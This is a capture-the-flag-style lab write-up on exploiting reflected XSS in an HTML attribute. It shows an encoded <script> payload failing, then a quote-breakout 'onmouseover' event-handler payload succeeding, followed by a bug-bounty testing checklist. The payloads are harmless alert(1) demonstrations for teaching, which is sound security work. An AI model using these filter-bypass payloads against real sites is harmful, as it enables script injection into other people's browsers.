## Lab Information

- **Category:** Cross-Site Scripting (XSS)
- **Type:** Reflected XSS
- **Context:** HTML Attribute
- **Difficulty:** Apprentice

---

## Objective

Identify and exploit a reflected XSS vulnerability in the blog search functionality.

The application HTML-encodes angle brackets, so the attack must escape the existing HTML attribute and inject an event handler that executes JavaScript.

---

## Vulnerability

The `search` parameter is reflected into an HTML attribute.

However, angle brackets are HTML-encoded.

For example, the payload:

```html
<script>alert(1)</script>
```

is reflected as:

```html
&lt;script&gt;alert(1)&lt;/script&gt;
```

Therefore, the browser does not interpret the `<script>` tag as HTML.

---

## Testing Process

### 1. Identify the Reflection

First, submit a unique test value:

```text
testxss123
```

The response contained:

```text
0 search results for 'testxss123'
```

This confirms that the `search` parameter is reflected.

---

### 2. Test HTML Injection

Try a basic XSS payload:

```html
<script>alert(1)</script>
```

The response showed:

```html
&lt;script&gt;alert(1)&lt;/script&gt;
```

This indicates that the application HTML-encodes:

```text
<
>
```

So a normal `<script>` injection does not work.

---

## 3. Identify the Context

Instead of assuming the input is reflected into the HTML body, inspect the surrounding HTML.

The input is reflected inside an HTML attribute.

Conceptually:

```html
<input value="USER_INPUT">
```

This changes the attack strategy.

The goal is now:

```text
Break out of the attribute
        ↓
Inject a new attribute
        ↓
Add an event handler
        ↓
Execute JavaScript
```

---

## 4. Attribute Injection

Payload:

```html
"onmouseover="alert(1)
```

The payload attempts to close the existing attribute and inject a new event handler.

Conceptually, the resulting HTML becomes similar to:

```html
<input value=""onmouseover="alert(1)">
```

The injected event handler can execute JavaScript when the event is triggered.

---

## 5. Successful Exploitation

The payload:

```html
"onmouseover="alert(1)
```

successfully triggered the `alert()` function.

This confirms that the application is vulnerable to reflected XSS despite HTML-encoding angle brackets.

---

# Why the First Payload Failed

Payload:

```html
<script>alert(1)</script>
```

was encoded to:

```html
&lt;script&gt;alert(1)&lt;/script&gt;
```

Therefore:

```text
<script>
```

was treated as text instead of an HTML element.

---

# Why the Attribute Payload Worked

The application only protected certain characters, specifically the angle brackets.

The attack did not require creating a new HTML tag.

Instead, it abused the existing HTML attribute context:

```text
Existing Attribute
        ↓
Break out using "
        ↓
Inject Event Handler
        ↓
JavaScript Execution
```

This demonstrates why **context analysis is more important than simply trying `<script>` payloads**.

---

# Key Takeaways

- HTML-encoding `<` and `>` does not automatically prevent XSS.
- Always identify the exact reflection context.
- An input reflected inside an attribute requires an attribute-based payload.
- Event handlers such as `onmouseover` can execute JavaScript without using `<script>`.
- When a basic XSS payload is encoded, analyze which characters are still usable.
- The important question is not:

> "Are `<` and `>` filtered?"

It is:

> "What HTML context am I inside, and what characters can I use to escape it?"

---

# Bug Bounty Notes

When testing a reflected parameter:

### Step 1 — Reflection

```text
testxss123
```

### Step 2 — Context

Determine whether the input is reflected inside:

```text
HTML
Attribute
JavaScript
URL
Template
```

### Step 3 — Character Filtering

Test whether these characters are encoded or removed:

```text
<
>
"
'
\
`
```

### Step 4 — Choose Context-Specific Payload

For an attribute context, investigate:

```text
Quote breakout
Event handlers
Alternative attributes
```

---

# Testing Checklist

- [x] Identify reflected parameter
- [x] Confirm reflection
- [x] Test basic HTML payload
- [x] Observe HTML encoding
- [x] Identify attribute context
- [x] Test quote breakout
- [x] Inject event handler
- [x] Confirm JavaScript execution

---
